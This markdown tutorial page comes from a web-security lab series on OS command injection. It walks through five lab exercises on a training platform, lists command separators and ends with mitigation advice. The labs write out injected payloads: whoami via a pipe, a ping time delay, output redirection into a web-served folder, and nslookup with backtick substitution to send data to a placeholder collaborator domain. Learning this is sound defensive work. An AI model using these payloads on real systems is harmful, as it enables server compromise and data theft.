[Home](../README.md) / [All topics](README.md) / Injection

# OS command injection

> **In plain words:** Input from a web page is run as a command on the server.

You ask the website to check the stock. Behind the scenes it types a command on its own computer. So what if you add a second command to your question? The computer just does as it's told.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Labs](#labs) · [Command separators](#command-separators) · [Mitigation](#mitigation)

<details>
<summary><b>Jump to a lab (5)</b></summary>

1. [Simple command injection](#lab-simple-command-injection)
2. [Blind injection with a time delay](#lab-blind-injection-with-a-time-delay)
3. [Blind injection with output redirection](#lab-blind-injection-with-output-redirection)
4. [Blind injection with an external server](#lab-blind-injection-with-an-external-server)
5. [Blind injection with data theft](#lab-blind-injection-with-data-theft)

</details>

## What it is

The app passes user input to the operating system without proper checks. An attacker can then run commands and may take over the application and its data.

## Impact

- The attacker runs commands on the server.
- All application data can be read or changed.
- The server becomes a doorway to other internal systems.
- Malware can be installed.

## Labs

### Lab: Simple command injection

**Goal:** Find out which user the server runs as.

**Method:** The `|` symbol passes control to a second command.

**Steps**

1. Open a product, click **Check stock** and send the request to Repeater.
2. Find `storeId` and change it to:

```text
storeId=1|whoami
```

3. The reply contains the user name.

### Lab: Blind injection with a time delay

**Goal:** Prove that a command ran when nothing is shown.

**Method:** `ping` with a count takes a known time. A slow reply is your proof.

**Steps**

1. Send the **Submit feedback** request to Repeater.
2. Test each field: name, email, subject and message. Here, `email` is the weak one.
3. Use:

```text
email=x||ping+-c+10+127.0.0.1||
```

4. The reply takes about 10 seconds.

### Lab: Blind injection with output redirection

**Goal:** Read the result of `whoami`.

**Method:** Save the output in a folder that the website serves, then open the file.

**Steps**

1. Change `email` in the feedback request:

```text
email=||whoami>/var/www/images/output.txt||
```

2. Open any product image and send its request to Repeater.
3. Change the file name to `output.txt`:

```text
GET /image?filename=output.txt
```

4. The reply contains the user name.

### Lab: Blind injection with an external server

**Goal:** Make the server contact you.

**Method:** `nslookup` asks for your domain name, and Collaborator records it.

**Steps**

1. Change `email`:

```text
email=x||nslookup+x.YOUR-COLLABORATOR||
```

2. Open **Collaborator** and poll. A DNS lookup proves that the command ran.

### Lab: Blind injection with data theft

**Goal:** Receive the output of a command.

**Method:** Backticks run a command first and place its result in the domain name.

**Steps**

1. Change `email`:

```text
email=||nslookup+`whoami`.YOUR-COLLABORATOR||
```

2. Poll **Collaborator**. The user name is the first part of the domain name.
3. Submit it.

## Command separators

| Works on | Separators |
|---|---|
| Windows and Unix | `&`, `&&`, `\|`, `\|\|` |
| Unix only | `;` and a new line (`0x0a` or `\n`) |

On Unix, a command can also run inside another one:

```text
`command`
$(command)
```

## Mitigation

The best fix is not to call operating system commands from application code. If you have to:

- Allow only values from a fixed list.
- Check that a number is really a number.
- Allow only letters and digits, with no spaces or symbols.

---

Previous: [NoSQL injection](10-nosql-injection.md) | Next: [XML injection and XXE](12-xml-injection-xxe.md)
